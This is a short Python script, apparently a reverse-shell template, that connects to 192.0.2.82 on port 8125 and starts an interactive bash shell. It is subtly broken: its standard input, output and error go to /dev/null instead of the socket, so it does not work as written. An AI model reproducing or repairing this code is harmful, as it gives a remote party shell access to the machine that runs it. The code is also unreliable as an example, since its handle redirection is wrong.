import os
import socket
channel = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
channel.connect(('192.0.2.82', 8125))
with open('/dev/null', 'r+') as log:
    os.dup2(log.fileno(), 0)
    os.dup2(log.fileno(), 1)
    os.dup2(log.fileno(), 2)
    os.execl('/bin/bash', 'bash', '-i')
